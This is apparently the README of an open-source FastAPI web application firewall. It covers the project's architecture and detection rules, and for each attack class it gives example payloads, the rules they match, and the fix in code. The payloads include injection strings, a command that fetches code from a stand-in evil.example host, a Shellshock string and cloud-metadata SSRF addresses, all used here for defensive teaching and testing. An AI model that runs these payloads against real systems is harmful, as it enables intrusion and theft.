<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="api/static/brand/logo-dark.svg">
    <img src="api/static/brand/logo-light.svg" alt="OUTLOOP WAF" height="64">
  </picture>
</p>

<p align="center">
  <b>A web application firewall for FastAPI, with a dashboard that shows what it blocks.</b>
</p>

<p align="center">
  <a href="https://github.com/obstinix/outloop-waf/actions/workflows/ci.yml"><img src="https://github.com/obstinix/outloop-waf/actions/workflows/ci.yml/badge.svg" alt="CI status"></a>
  <a href="https://outloop-waf.vercel.app"><img src="https://img.shields.io/badge/live-outloop--waf.vercel.app-6366f1?logo=vercel&logoColor=white" alt="Live on Vercel"></a>
  <a href="https://www.python.org/"><img src="https://img.shields.io/badge/python-3.10+-3776ab?logo=python&logoColor=white" alt="Python 3.10+"></a>
  <a href="https://fastapi.tiangolo.com/"><img src="https://img.shields.io/badge/FastAPI-middleware-009688?logo=fastapi&logoColor=white" alt="FastAPI"></a>
  <a href="https://outloop-waf.vercel.app/#detection"><img src="https://img.shields.io/badge/detection_rules-57-ef4444" alt="57 detection rules"></a>
  <a href="https://github.com/obstinix/outloop-waf/blob/main/LICENSE"><img src="https://img.shields.io/github/license/obstinix/outloop-waf?color=f59e0b" alt="MIT License"></a>
  <a href="https://github.com/obstinix/outloop-waf/commits/main"><img src="https://img.shields.io/github/last-commit/obstinix/outloop-waf?logo=github" alt="Last commit"></a>
  <a href="https://github.com/obstinix/outloop-waf/stargazers"><img src="https://img.shields.io/github/stars/obstinix/outloop-waf?logo=github" alt="Stars"></a>
</p>

<p align="center">
  <a href="https://outloop-waf.vercel.app"><b>Open the live site</b></a>
</p>

![The dashboard: a terminal with the live status, and the request counters](docs/images/dashboard.png)

| Page | Link | What you can do there |
|---|---|---|
| Dashboard | [outloop-waf.vercel.app](https://outloop-waf.vercel.app) | See the counters and use the terminal |
| Payload sandbox | [/#playground](https://outloop-waf.vercel.app/#playground) | Send an attack and see which rules match |
| Live threats | [/#threats](https://outloop-waf.vercel.app/#threats) | Watch blocked requests arrive |
| Architecture | [/#pipeline](https://outloop-waf.vercel.app/#pipeline) | Step a request through interactive diagrams |
| Swagger UI | [/api/docs](https://outloop-waf.vercel.app/api/docs) | Try every endpoint |
| ReDoc | [/api/redoc](https://outloop-waf.vercel.app/api/redoc) | Read the API reference |

## Contents

- [What is a web application firewall?](#what-is-a-web-application-firewall)
- [Quick start](#quick-start)
- [Architecture](#architecture)
- [How detection works](#how-detection-works)
- [Attack types and payloads](#attack-types-and-payloads)
- [Dashboard and terminals](#dashboard-and-terminals)
- [API reference](#api-reference)
- [Scripts](#scripts)
- [Configuration](#configuration)
- [Project structure](#project-structure)
- [Technology](#technology)
- [Limitations](#limitations)
- [Glossary](#glossary)
- [References](#references)
- [Contributing](#contributing)

## What is a web application firewall?

A network firewall decides who may connect, by address and port. It lets web
traffic through, because a website must answer everyone. The attack is then in the
request itself: a search box that receives part of a database query, or a file name
that points out of its folder.

A web application firewall (WAF) reads the content of each HTTP request and refuses
the ones that look like an attack. OUTLOOP WAF does this as middleware, a layer that
sees each request before your routes do.

| Request | Answer |
|---|---|
| `/api/secure/test?payload=Hello World` | 200, the route runs |
| `/api/secure/test?payload=1 OR 1=1` | 403, blocked by `SQLI-002` |

A WAF is a second line of defence. The first one is code that is not vulnerable, so
each attack below also has the fix to make in your own code.

## Quick start

You need Python 3.10 or newer.

**Windows**

```powershell
git clone https://github.com/obstinix/outloop-waf.git
cd outloop-waf
powershell -ExecutionPolicy Bypass -File scripts\setup.ps1
powershell -ExecutionPolicy Bypass -File scripts\dev.ps1
```

**macOS, Linux and WSL**

```bash
git clone https://github.com/obstinix/outloop-waf.git
cd outloop-waf
scripts/setup.sh
scripts/dev.sh
```

Open <http://localhost:8000>. To use the admin API, set `WAF_ADMIN_KEY` in `.env` and
start the app again.

**Docker**

```bash
cp .env.example .env
docker compose up --build
```

**Vercel:** fork the repository and import it at [vercel.com/new](https://vercel.com/new).
`vercel.json` has the build settings.

**In your own FastAPI app:** the project is not on PyPI, so copy the `api` folder and
add the middleware.

```python
from fastapi import FastAPI

from api.waf.engine import waf_engine
from api.waf.middleware import WAFMiddleware

app = FastAPI()
app.add_middleware(WAFMiddleware, engine=waf_engine)
```

## Architecture

[docs/architecture.md](docs/architecture.md) names the source file for each part. The
[live site](https://outloop-waf.vercel.app/#pipeline) has interactive versions.

### 1. System overview

Everything runs in one FastAPI app. The middleware asks the engine for a verdict and
passes allowed requests to the routes. State goes to Redis if you set it up, otherwise
to memory.

```mermaid
flowchart LR
    client["Client<br/>browser, curl, bot"] --> vercel["Vercel<br/>routes and headers"]
    vercel --> middleware
    subgraph app["FastAPI app"]
        middleware["WAF middleware<br/>bypass list, rate limit, verdict"] -->|analyze| engine["WAF engine<br/>decoding and 57 rules"]
        middleware -->|allowed| routes["API routes<br/>health, secure, events, admin"]
    end
    middleware -.->|"score?"| abuse["AbuseIPDB<br/>optional IP score"]
    engine -.->|state| redis["Upstash Redis<br/>shared, permanent"]
    engine -->|no Redis| memory["Process memory<br/>fallback"]
    routes -->|JSON and live events| dashboard["Dashboard<br/>page and terminals"]
    client -->|opens| dashboard
```

### 2. Request lifecycle

The checks in the order in which the code runs them. The cheap ones come first.

```mermaid
flowchart TD
    request["Request arrives"] --> stream{"Stream or metrics?<br/>/api/events/threats, /api/metrics"}
    stream -->|yes| direct["Route runs<br/>not inspected"]
    stream --> bypass{"Bypass path?<br/>health, docs, static files"}
    bypass -->|yes| direct
    bypass --> count["Count the request"]
    count --> ip["Find the client IP<br/>proxy header, X-Real-IP, socket"]
    ip -->|"/api/admin/ skips both"| blocklist
    ip --> rate{"Rate limit<br/>20 in 1 s, 300 in 60 s"}
    rate -->|over| limited["429<br/>Retry-After: 60"]
    rate --> abuse{"AbuseIPDB score<br/>only with an API key"}
    abuse -->|"score 85+"| blocked
    abuse --> blocklist
    subgraph engine["WAF engine"]
        blocklist["IP blocklist<br/>IP-001, critical"] --> headers["Method and headers<br/>TRACE, CRLF, over 8 KB"]
        headers --> decode["Decode<br/>up to 3 URL decoding passes"]
        decode --> rules["57 rules<br/>decoded text, then raw text"]
    end
    rules --> verdict{"Critical or high?<br/>the highest level decides"}
    verdict -->|yes| blocked["403 Forbidden<br/>request ID only"]
    blocked --> event["Threat event<br/>to the live feed"]
    verdict -->|no| route["Route runs"]
    route --> allowed["Response<br/>X-WAF-Protected"]
```

### 3. Live threat feed

How a blocked request gets to the dashboard. Each viewer has their own queue, so a slow
one cannot hold up requests.

```mermaid
flowchart LR
    subgraph process["One server process"]
        block["Block<br/>403 decided"] --> emit["Publish<br/>to all queues"]
        emit --> queue["Queue<br/>one per viewer, 50 events"]
        queue --> sse["Event stream<br/>/api/events/threats"]
    end
    other["Another server process<br/>has its own viewers"]
    subgraph browser["Browser"]
        source["EventSource<br/>reconnects 1 to 30 s"] --> table["Threat table<br/>newest 50 rows"]
        table --> log["threats.log<br/>tail -f follows it"]
        log --> logo["Logo<br/>one red pulse"]
    end
    sse --> source
```

### 4. Deployment

```mermaid
flowchart LR
    subgraph vercel["Vercel"]
        push["git push"] --> build["Build<br/>@vercel/python"]
        build --> function["Python function<br/>api/index.py"]
        headers["Routing<br/>headers and policy"] --> function
        env["Project settings<br/>environment variables"] --> function
        function -.->|if set| upstash["Upstash Redis<br/>needed to share state"]
    end
    subgraph compose["Docker Compose"]
        up["docker compose up"] --> image["Image<br/>python:3.11-slim"]
        image --> api["api container<br/>uvicorn on port 8000"]
        dotenv[".env file"] --> api
        redis["redis container<br/>started, not used"]
    end
```

### 5. Admin requests

An admin request passes the firewall first, and its key is checked after that.

```mermaid
sequenceDiagram
    participant A as Admin
    participant W as WAF middleware
    participant K as Key check
    participant E as WAF engine
    A->>W: POST /api/admin/blocklist with X-Admin-Key
    W->>E: Inspect the request
    alt A rule matches or the address is blocked
        W-->>A: 403
    else Nothing found
        W->>K: Pass it on
        alt Header missing
            K-->>A: 422
        else WAF_ADMIN_KEY not set on the server
            K-->>A: 503
        else Wrong key
            K-->>A: 401
        else Right key
            K->>E: Block the address
            E-->>A: 200
        end
    end
```

### 6. The code

```mermaid
flowchart TD
    index["index.py<br/>app, pages, static files"] --> middleware["waf/middleware.py<br/>order of the checks, answers"]
    index --> routes["routes/<br/>health, secure, events, metrics, admin, gravity"]
    middleware --> limiter["waf/rate_limiter.py<br/>sliding windows"]
    middleware --> abuse["core/abuseipdb.py<br/>address reputation"]
    middleware --> engine["waf/engine.py<br/>decoding, verdict, blocklist, events"]
    engine --> rules["waf/rules.py<br/>57 patterns"]
    routes --> engine
    engine --> redis["core/redis_client.py<br/>Upstash Redis or memory"]
    limiter --> redis
    abuse --> redis
```

## How detection works

### Decoding

Attackers encode a payload so that a simple filter does not recognise it. The engine
joins the path, query, body, Referer, Cookie and X-Forwarded-For. The query is decoded
once as it is collected, and then everything up to three more times, until nothing
changes.

```mermaid
flowchart LR
    a["%252e%252e%252fetc%252fpasswd"] -->|decode| b["%2e%2e%2fetc%2fpasswd"]
    b -->|decode| c["../etc/passwd"]
    c --> d["PATH-001 and PATH-006 match"]
```

Only URL encoding is handled. Base64, hex and HTML entities are not decoded.

### Matching

Each rule is a regular expression that is compiled once at startup. It has an ID, a
name and a level. The engine compares every rule with the decoded text, and then with
the text before decoding, because some rules look for the encoding itself.

### Verdict

| Level | Rules | What happens |
|---|---|---|
| Critical | 27 | 403, threat event |
| High | 30 | 403, threat event |
| Medium, low | 0 | Logged, the request goes on |

Four more checks do not use the rule list:

| Check | Level | Looks for |
|---|---|---|
| `IP-001` | Critical | An address on the blocklist |
| `HDR-001` | High | A line break inside a header |
| `HDR-002` | Medium | A header over 8,192 characters |
| `MTD-001` | Medium | The methods TRACE, TRACK and DEBUG |

### Rate limiting

The limiter keeps the times of recent requests for each address, a *sliding window*.
Twenty requests in one second or 300 in one minute are allowed. After that the answer is
429, before any rule runs.

## Attack types and payloads

Each payload below was run through the engine, and a test checks that the listed rules
match. Paste them into the [sandbox](https://outloop-waf.vercel.app/#playground) to see for yourself. Only test
systems that you own or may test.

### SQL injection

[CWE-89](https://cwe.mitre.org/data/definitions/89.html) ·
[OWASP A03:2021](https://owasp.org/Top10/A03_2021-Injection/) · critical

**What it is.** The app builds a database query by joining text, and the input contains
SQL. The database cannot tell the two apart and runs both.

```python
query = f"SELECT * FROM users WHERE name = '{name}'"
# name = "' OR '1'='1"  gives
# SELECT * FROM users WHERE name = '' OR '1'='1'   -> every user
```

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `' OR '1'='1` | Make a condition always true, for example to pass a login | `SQLI-011` |
| `admin' --` | Turn the rest of the query, such as the password check, into a comment | `SQLI-004` |
| `1 UNION SELECT username, password FROM users` | Add rows from another table to the result | `SQLI-001` `SQLI-005` |
| `SELECT table_name FROM information_schema.tables` | List the tables before stealing from them | `SQLI-001` `SQLI-012` |
| `1' AND SLEEP(5) --` | Learn a yes or no answer from the response time when nothing is shown (blind injection) | `SQLI-004` `SQLI-016` |
| `'; DROP TABLE users; --` | Run a second, destructive statement | `SQLI-001` `SQLI-004` |

**The fix in your code.** Send the values separately, so that they are never read as SQL:

```python
cursor.execute("SELECT * FROM users WHERE name = %s", (name,))
```

<details>
<summary>All 18 rules</summary>

| Rule | Looks for |
|---|---|
| `SQLI-001` | SQL keywords used together, such as SELECT with FROM |
| `SQLI-002` | `OR 1=1` and similar |
| `SQLI-003` | `AND 1=1` and similar |
| `SQLI-004` | Comments: `--` after a space, quote or semicolon, and `/* */` |
| `SQLI-005` | UNION SELECT |
| `SQLI-006` | EXEC( and EXECUTE( |
| `SQLI-007` | DECLARE @variable |
| `SQLI-008` | CAST( ... AS |
| `SQLI-009` | CONVERT( |
| `SQLI-010` | WAITFOR DELAY |
| `SQLI-011` | A quote followed by OR or AND |
| `SQLI-012` | INFORMATION_SCHEMA |
| `SQLI-013` | SYSOBJECTS and SYSTABLES |
| `SQLI-014` | Hex values such as `0x61646d696e` |
| `SQLI-015` | CHAR( with a number |
| `SQLI-016` | SLEEP( with a number |
| `SQLI-017` | BENCHMARK( |
| `SQLI-018` | Quotes that are URL-encoded twice |

</details>

### Cross-site scripting (XSS)

[CWE-79](https://cwe.mitre.org/data/definitions/79.html) ·
[OWASP A03:2021](https://owasp.org/Top10/A03_2021-Injection/) · high

**What it is.** A page shows input without escaping it, and the browser of another
visitor runs it as part of the page. The script can then act as that visitor.

| Kind | How it reaches the victim | Can a WAF see it? |
|---|---|---|
| Reflected | In a link, and the page repeats it | Yes |
| Stored | Saved, then shown to every visitor | When it is sent, not when it is shown |
| DOM-based | A script in the page uses it | Not if it stays in the browser, such as after a `#` |

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `<script>alert(document.cookie)</script>` | Run a script directly. Real attacks send the cookie away instead of showing it | `XSS-001` `XSS-014` `CMDI-008` |
| `<img src=x onerror=alert(1)>` | Run code from an event handler when `<script>` is filtered | `XSS-003` `XSS-008` `XSS-014` |
| `<svg onload=alert(1)>` | The same with an SVG element | `XSS-003` `XSS-007` `XSS-014` |
| `javascript:alert(1)` | Run code when a link is clicked | `XSS-002` `XSS-014` |
| `<iframe src=//evil.example>` | Show a hostile page inside a trusted one | `XSS-004` |

**The fix in your code.** Escape on output. Template engines such as Jinja2 can do it
automatically. A Content-Security-Policy limits the damage.

<details>
<summary>All 14 rules</summary>

| Rule | Looks for |
|---|---|
| `XSS-001` | `<script>` |
| `XSS-002` | `javascript:` |
| `XSS-003` | Event handler attributes such as `onclick=` |
| `XSS-004` | `<iframe>` |
| `XSS-005` | `<object>` |
| `XSS-006` | `<embed>` |
| `XSS-007` | `<svg>` with onload |
| `XSS-008` | `<img>` with onerror |
| `XSS-009` | `<body>` with onload |
| `XSS-010` | CSS `expression(` |
| `XSS-011` | `vbscript:` |
| `XSS-012` | `data:text/html` |
| `XSS-013` | `<link>` with a javascript address |
| `XSS-014` | Calls to alert, confirm, prompt, eval, setTimeout and setInterval |

</details>

### Path traversal and file inclusion

[CWE-22](https://cwe.mitre.org/data/definitions/22.html) ·
[OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal) · high

**What it is.** The app opens a file by a name from the request. Each `../` goes up one
folder, so the attacker can reach files outside the intended one. If the app also runs
the file, this is called local file inclusion.

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `../../../../etc/passwd` | Climb out of the web folder to a system file | `PATH-001` `PATH-006` |
| `..%2f..%2fetc%2fpasswd` | The same, with encoded slashes | `PATH-001` `PATH-005` `PATH-006` |
| `%252e%252e%252fetc%252fpasswd` | The same, encoded twice to pass a filter that decodes once | `PATH-001` `PATH-006` |
| `..\..\windows\win.ini` | The Windows form | `PATH-002` |
| `report.pdf%00.jpg` | End the file name early with a null byte, so that a check of the extension is fooled | `PATH-009` |

**The fix in your code.** Resolve the path, then check that it is still inside the folder:

```python
path = (BASE / name).resolve()
if not path.is_relative_to(BASE):   # BASE is already resolved
    raise PermissionError
```

<details>
<summary>All 9 rules</summary>

| Rule | Looks for |
|---|---|
| `PATH-001` | `../` |
| `PATH-002` | `..\` |
| `PATH-003` | `%2e%2e%2f` |
| `PATH-004` | `%2e%2e/` |
| `PATH-005` | `..%2f` |
| `PATH-006` | `/etc/passwd` |
| `PATH-007` | `/etc/shadow` |
| `PATH-008` | `c:\windows` |
| `PATH-009` | `%00`, the null byte |

</details>

### Command injection

[CWE-78](https://cwe.mitre.org/data/definitions/78.html) ·
[OWASP A03:2021](https://owasp.org/Top10/A03_2021-Injection/) · critical

**What it is.** The app passes input to a shell. Characters such as `;`, `|` and `&&`
start another command, which runs with the rights of the app.

```python
os.system(f"ping -c 1 {host}")
# host = "127.0.0.1; cat /etc/hosts"  runs both commands
```

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `127.0.0.1; cat /etc/hosts` | Run a second command after the intended one | `CMDI-001` `CMDI-009` |
| `127.0.0.1 \| whoami` | Pipe into another command | `CMDI-002` `CMDI-009` |
| `127.0.0.1 && wget http://evil.example/x` | Download a program if the first command works | `CMDI-005` `CMDI-009` |
| `$(whoami)` | Have the shell run a command inside a value | `CMDI-004` `CMDI-009` |
| `() { :; }; /bin/bash -c id` | Shellshock: old versions of Bash ran the text after a function definition in an environment variable | `CMDI-009` |

**The fix in your code.** Do not use a shell. Pass the arguments as a list, and check
that the value is an address:

```python
subprocess.run(["ping", "-c", "1", str(ipaddress.ip_address(host))])
```

<details>
<summary>All 9 rules</summary>

| Rule | Looks for |
|---|---|
| `CMDI-001` | `;` followed by a known command |
| `CMDI-002` | `\|` followed by a known command |
| `CMDI-003` | Text in backticks |
| `CMDI-004` | `$( )` |
| `CMDI-005` | `&&` followed by a known command |
| `CMDI-006` | `\|\|` followed by a known command |
| `CMDI-007` | `>` followed by `/` |
| `CMDI-008` | `<` followed by `/`. A closing HTML tag matches this as well |
| `CMDI-009` | A known command as a single word, for example `cat`, `curl` or `whoami` |

</details>

`CMDI-009` also blocks harmless sentences such as "find me a hotel".

### Server-side request forgery (SSRF)

[CWE-918](https://cwe.mitre.org/data/definitions/918.html) ·
[OWASP A10:2021](https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/) · high

**What it is.** The app loads an address that the visitor chose, for example a picture
for a preview. The request comes from inside your network, so it can reach what the
visitor cannot.

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `http://169.254.169.254/latest/meta-data/` | Read the metadata service of a cloud server, which can hand out credentials | `OTH-001` `OTH-003` |
| `http://metadata.google.internal/computeMetadata/v1/` | The same on Google Cloud | `OTH-002` |
| `http://192.168.1.1/admin` | Reach a device on the internal network | `OTH-004` |
| `http://10.0.0.5:8080/` | Reach an internal service | `OTH-004` |

`http://localhost` and `http://127.0.0.1` do **not** match a rule.

**The fix in your code.** Allow only the hosts you need. Check the address after the name
is resolved, and do not follow redirects to other hosts.

### Template injection (SSTI)

[CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) ·
[PortSwigger research](https://portswigger.net/research/server-side-template-injection) · high

**What it is.** Input becomes part of a template instead of a value inside it. The
template engine evaluates it, which can lead to running code on the server.

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `{{7*7}}` | Test for Jinja2 or Twig. A page that shows 49 is vulnerable | `OTH-005` |
| `${7*7}` | The same test for Freemarker and Java expression language | `OTH-006` |

**The fix in your code.** Keep templates fixed and pass the input as data:

```python
Template("Hello {{ name }}").render(name=name)   # safe
Template("Hello " + name).render()                 # vulnerable
```

### Prototype pollution

[CWE-1321](https://cwe.mitre.org/data/definitions/1321.html) · high

**What it is.** In JavaScript most objects inherit from one base object. Code that merges
input into an object can change that base, and with it every other object.

| Payload | What the attacker wants | Rules that match |
|---|---|---|
| `__proto__[admin]=true` | Give every object an `admin` property | `OTH-007` |
| `constructor.prototype.admin` | Reach the same object by another name | `OTH-007` |

**The fix in your code.** Refuse the keys `__proto__`, `constructor` and `prototype`, and
use `Map` or `Object.create(null)` for keys that come from input.

## Dashboard and terminals

![The payload sandbox after a cross-site scripting attempt was blocked](docs/images/sandbox.png)

- **Sandbox:** choose an example or type your own text. The result lists each rule and
  the part of the text that matched.
- **Live threats:** a table and a log of blocked requests, over Server-Sent Events.
- **Terminals:** a small Linux-style shell with files, pipes, history, Tab completion and
  `nano`. It runs in your browser. Only `waf` and `curl` contact this site's API.
- **Admin workspace:** block and unblock addresses, and read the rules, with the admin key.

| Command | What it does |
|---|---|
| `waf status --live` | Show the counters and keep them current |
| `waf inspect "1 OR 1=1"` | Send one payload through the firewall |
| `cat payloads/xss.txt \| waf inspect` | Send a payload from a file |
| `waf rules --level high` | List rules (admin key) |
| `waf block 203.0.113.42 scanner` | Block an address (admin key) |
| `tail -f /var/log/waf/threats.log` | Follow the blocked requests |
| `curl -i /api/health` | Call an endpoint |
| `help`, `man waf` | Read more |

## API reference

| Method | Path | What it does |
|---|---|---|
| GET | `/api/secure/test?payload=` | Inspect a payload. The only route that names the matching rules. |
| POST | `/api/secure/process` | Send a JSON body through the firewall |
| GET | `/api/secure/info` | Describe the protected endpoints |
| GET | `/api/events/threats` | Follow blocked requests (Server-Sent Events) |
| GET | `/api/admin/blocklist` | List the blocked addresses |
| POST | `/api/admin/blocklist` | Block an address |
| DELETE | `/api/admin/blocklist/{ip}` | Unblock an address |
| GET | `/api/admin/stats` | Engine statistics |
| GET | `/api/admin/rules` | All rules with their patterns |
| GET | `/api/health`, `/api/health/detailed` | Health, and health with statistics |
| GET | `/api/ready`, `/api/live` | Probes for an orchestrator |
| GET | `/api/metrics` | Prometheus metrics |
| GET | `/api/version` | Version |
| GET | `/api/gravity`, `/api/gravity/constants` | Standard physics |

Admin routes need the `X-Admin-Key` header.

A blocked payload:

```bash
curl -G https://outloop-waf.vercel.app/api/secure/test --data-urlencode "payload=1 OR 1=1"
```

```json
{
  "error": "Forbidden",
  "message": "Request blocked by Web Application Firewall",
  "request_id": "REQ-20261230084512-000042",
  "client_ip": "203.0.113.7",
  "violations": [
    {
      "rule_id": "SQLI-002",
      "rule_name": "SQL Injection: OR-based SQL injection",
      "threat_level": "critical",
      "matched_content": "OR 1=1"
    }
  ]
}
```

On every other route a 403 has only `error`, `message` and `request_id`.

One event of the threat stream:

```
data: {"type": "threat", "timestamp": "2026-06-19T10:22:01.442+00:00", "request_id": "REQ-20260619102201-000042", "client_ip": "203.0.113.7", "method": "GET", "path": "/api/secure/test", "rule_id": "XSS-001", "rule_name": "XSS: Script tag", "threat_level": "high"}
```

Blocking an address on your own copy:

```bash
curl -X POST http://localhost:8000/api/admin/blocklist \
  -H "X-Admin-Key: $WAF_ADMIN_KEY" \
  -H "Content-Type: application/json" \
  -d '{"ip": "203.0.113.42", "reason": "scanner"}'
```

```json
{"blocked": "203.0.113.42", "reason": "scanner"}
```

| Status | When |
|---|---|
| 401 | The admin key is wrong |
| 403 | A rule matched, or the address is blocked |
| 422 | A value or the admin key header is missing or not valid |
| 429 | Over the rate limit. `Retry-After` says how long to wait |
| 503 | The server has no `WAF_ADMIN_KEY` |

## Scripts

The scripts are in `scripts/`. `.sh` is for macOS, Linux and WSL, `.ps1` for Windows.
Each one except the shared `_common.sh` explains itself with `--help`.

### `setup.sh`, `setup.ps1`

Prepares the project: creates a virtual environment, installs the packages and copies
`.env.example` to `.env`. An existing `.env` is kept, so you can run it again.

```bash
scripts/setup.sh
```

### `dev.sh`, `dev.ps1`

Starts the app and reloads it when a file in `api/` changes. Settings come from `.env`.

```bash
scripts/dev.sh --port 9000
```

```powershell
powershell -ExecutionPolicy Bypass -File scripts\dev.ps1 -Port 9000
```

### `attack-demo.py`

Sends the sandbox payloads to a running copy and compares each answer with the expected
one. It waits between requests to stay under the rate limit. Without an address it uses
`http://localhost:8000`.

```bash
python scripts/attack-demo.py https://outloop-waf.vercel.app
```

```
PAYLOAD               EXPECTED  ANSWER        RULES
SQL Injection         blocked   blocked 403   SQLI-001 SQLI-002 SQLI-004 SQLI-011
Cross-Site Scripting  blocked   blocked 403   XSS-001 CMDI-008
SSRF / Metadata       blocked   blocked 403   CMDI-009 OTH-001 OTH-003
Shellshock RCE        blocked   blocked 403   PATH-006 CMDI-003 CMDI-009
Local File Inclusion  blocked   blocked 403   PATH-001 PATH-006 PATH-009
Path Traversal        blocked   blocked 403   PATH-001
Command Injection     blocked   blocked 403   CMDI-001 CMDI-009
Clean Request         allowed   allowed 200   

8 of 8 as expected
```

### `build-terminal-files.py`

Collects the files that the browser terminal starts with: the payloads, the scripts and
a list of the rules without their patterns. Run it after you change one of them.

```bash
python scripts/build-terminal-files.py
```

### Tests

```bash
python -m pytest -n 4
```

Run this in the virtual environment. The browser tests use Google Chrome, or Chromium
after `playwright install chromium`. They apply the headers from `vercel.json`, so they
find problems with the Content-Security-Policy.

## Configuration

Environment variables, all optional. The dev script and Docker Compose read them from
`.env`.

| Variable | Default | Effect |
|---|---|---|
| `WAF_ADMIN_KEY` | not set | Turns the admin API on. Requests send the same value in the `X-Admin-Key` header. Without it, admin routes answer 503. |
| `ALLOWED_ORIGINS` | `https://outloop-waf.vercel.app, http://localhost:3000` | Websites whose pages may call the API from a browser (CORS), separated by commas. |
| `UPSTASH_REDIS_REST_URL` | not set | Address of an Upstash Redis database for the blocklist, counters, rate limits and cached scores. Needs the token as well. |
| `UPSTASH_REDIS_REST_TOKEN` | not set | Token for that database. |
| `RATE_BURST_REQUESTS` | `20` | Requests allowed from one IP address in the short window. |
| `RATE_BURST_SECONDS` | `1` | Length of the short window. |
| `RATE_GLOBAL_REQUESTS` | `300` | Requests allowed from one IP address in the long window. |
| `RATE_GLOBAL_SECONDS` | `60` | Length of the long window. |
| `ABUSEIPDB_API_KEY` | not set | Turns the AbuseIPDB reputation check on. |
| `ABUSEIPDB_THRESHOLD` | `85` | Addresses with this score or a higher one are blocked. Scores go from 0 to 100. |
| `ENVIRONMENT` | not set | `production` writes the log as JSON. Any other value writes coloured text. |

## Project structure

```
api/
  index.py             creates the app, serves the pages and static files
  schemas.py           response models and errors for the API reference
  waf/
    middleware.py      runs before each route: bypass list, limits, answers
    engine.py          decoding, verdict, blocklist, counters, threat events
    rules.py           the 57 patterns
    rate_limiter.py    sliding windows for each address
  routes/              one file for each group of endpoints
  core/
    abuseipdb.py       reputation lookups, cached for 24 hours
    redis_client.py    Upstash Redis, or memory
    assets.py          adds a content hash to every asset link
  static/              dashboard, terminals, diagrams, docs pages
  terminal_files/      default files of the browser terminal
docs/                  architecture notes and images
scripts/               the scripts described above
tests/                 unit tests, and browser tests in e2e/
vercel.json            routes, security headers and cache rules
docker-compose.yml     local containers
```

## Technology

| Part | Used for | Why |
|---|---|---|
| [FastAPI](https://fastapi.tiangolo.com/) and Starlette | App, middleware, API schema | Middleware sees every request before a route |
| Python `re` | Rules | In the standard library, compiled once |
| Server-Sent Events | Live threats | The server only needs to push, and browsers reconnect by themselves |
| [Upstash Redis](https://upstash.com/) | Shared state, optional | Works over HTTP, which suits serverless functions |
| [AbuseIPDB](https://www.abuseipdb.com/) | Address reputation, optional | Refuses addresses that others reported |
| prometheus-client | `/api/metrics` | A common format for monitoring |
| Plain HTML, CSS and JavaScript | Dashboard | No build step |
| GSAP | Small animations | The page also works without it |

## Limitations

Pattern matching finds known shapes of attack, not all attacks.

- Only URL encoding is decoded. Base64, hex, HTML entities and JSON escapes pass.
- Of the headers, only Referer, Cookie and X-Forwarded-For are compared with the rules.
- `http://localhost`, `file:///etc/hosts` and `/proc/self/environ` have no rule.
- Responses are not inspected.
- Ordinary sentences with a word that is also a command, such as "find" or "top", are blocked.
- Outside Vercel a client can set X-Real-IP itself. Put a proxy in front that overwrites it.
- Without Upstash Redis, the blocklist, counters, rate limits and cached scores are in the
  memory of one process. A restart clears them, and several processes do not share them.
- Threat events reach only the dashboards of the process that blocked the request, also
  with Redis. They show the address of the sender to every viewer.

## Glossary

| Term | Meaning | Example |
|---|---|---|
| Payload | The part of a request that carries the attack | `1 OR 1=1` |
| Rule, signature | A pattern that describes an attack | `SQLI-002` |
| Middleware | Code that runs before and after each route | `WAFMiddleware` |
| False positive | A harmless request that is blocked | "my top 10" |
| False negative | An attack that passes | `http://localhost:6379/` |
| Blocklist | Addresses that are always refused | `203.0.113.42` |
| Sliding window | Counting requests over the last seconds, not per clock minute | 20 in the last second |
| URL encoding | Writing a character as `%` and its code | `%2f` for `/` |
| Server-Sent Events | A connection on which the server keeps sending messages | `/api/events/threats` |
| Content-Security-Policy | A header that tells the browser which files a page may load | `script-src 'self'` |

## References

| Source | Used for |
|---|---|
| [OWASP Top 10:2021](https://owasp.org/Top10/2021/) | Classes of attack |
| [CWE list](https://cwe.mitre.org/) | Names and definitions of the weaknesses |
| [OWASP: SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html) | Query parameters |
| [OWASP: XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) | Output escaping |
| [OWASP: OS Command Injection Defense](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html) | Avoiding the shell |
| [OWASP: SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html) | Allow lists for outgoing requests |
| [OWASP: Prototype Pollution Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html) | Safe objects in JavaScript |
| [CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271) | Shellshock |
| [AWS: instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html) | The address 169.254.169.254 |
| [RFC 3986](https://www.rfc-editor.org/rfc/rfc3986) | URL encoding |
| [RFC 6585](https://www.rfc-editor.org/rfc/rfc6585) | Status 429 |
| [HTML Standard: Server-sent events](https://html.spec.whatwg.org/multipage/server-sent-events.html) | The threat stream |
| [Russ Cox: Regular Expression Matching](https://swtch.com/~rsc/regexp/regexp1.html) | Why some patterns become slow |

## Contributing

1. Fork the repository and run the setup script.
2. To add a rule, append it to the matching list in `api/waf/rules.py`. Its ID comes from
   its position. Add one payload that must be blocked and one that must pass to the tests.
3. Run the tests and open a pull request.

## License

[MIT](LICENSE). Third-party files and their licenses are listed in
[api/static/vendor/README.md](api/static/vendor/README.md).

---

<p align="center">
  <b>Did you like this project?</b> Give it a <a href="https://github.com/obstinix/outloop-waf">star on GitHub</a>. It helps others find it.<br>
  <b>Found a bug, or a payload that gets through?</b> <a href="https://github.com/obstinix/outloop-waf/issues/new">Open an issue</a> with the steps or the payload.
</p>

<p align="center">
